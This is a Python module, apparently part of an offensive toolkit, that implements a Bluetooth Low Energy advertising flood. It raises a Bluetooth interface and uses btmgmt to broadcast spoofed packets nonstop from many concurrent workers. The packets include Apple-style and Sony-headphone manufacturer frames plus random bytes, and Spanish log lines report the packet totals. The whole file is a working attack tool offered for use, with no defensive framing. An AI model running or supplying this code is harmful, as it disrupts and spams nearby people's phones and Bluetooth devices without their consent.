from ..core.utils import run_cmd, log, load_config
import asyncio
import random

ADVERTISING_DATA = [
    bytes.fromhex("1E 02 01 1A 1A FF 4C 00 02 15 FD A5 06 93 A4 E2 4F B1 C7 D3 3E 4D A5 A6 00 01 00 02 C5"),
    bytes.fromhex("1E 02 01 06 16 FF 53 4F 4E 59 20 57 48 2D 31 30 30 30 58 4D 34 00 00 00 00 00"),
    bytes.fromhex("02 01 06 03 03 1A FF 05 09 53 4F 4E 59 00"),
    bytes([random.randint(0,255) for _ in range(31)]),
    bytes.fromhex("11 FF 4C 00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E")
]

async def ble_flood(target=None, workers=None, burst=None, max_concurrent=None):
    config = load_config()
    interface = config['bluetooth']['ble']['interface']
    workers = workers or config['bluetooth']['ble']['workers']
    burst = burst or config['bluetooth']['ble']['burst']
    max_concurrent = max_concurrent or config['bluetooth']['ble']['max_concurrent']

    await run_cmd(['hciconfig', interface, 'up'])
    await run_cmd(['hciconfig', interface, 'leadv', '3'])
    await run_cmd(['btmgmt', '--index', '0', 'clr-adv'])

    stats = {}
    stop_event = asyncio.Event()

    async def send_packet(data):
        await run_cmd([
            'btmgmt', '--index', '0', 'add-adv',
            '-d', data.hex(), '-t', '0x00', '-D', '0', '-T', '0'
        ])

    async def worker(wid):
        count = 0
        tasks = []
        while not stop_event.is_set():
            for _ in range(burst):
                data = random.choice(ADVERTISING_DATA)
                tasks.append(asyncio.create_task(send_packet(data)))
                count += 1
                if len(tasks) >= max_concurrent:
                    await asyncio.gather(*tasks, return_exceptions=True)
                    tasks = []
                    if count % 2000 == 0:
                        log(f"W{wid}: {count:,} paquetes")
            if tasks:
                await asyncio.gather(*tasks, return_exceptions=True)
        stats[wid] = count

    workers_tasks = [asyncio.create_task(worker(i)) for i in range(workers)]
    try:
        await asyncio.gather(*workers_tasks)
    except KeyboardInterrupt:
        stop_event.set()
        await asyncio.gather(*workers_tasks, return_exceptions=True)
        total = sum(stats.values())
        log(f"Total: {total:,} paquetes enviados (~{total//3:,} PPS)")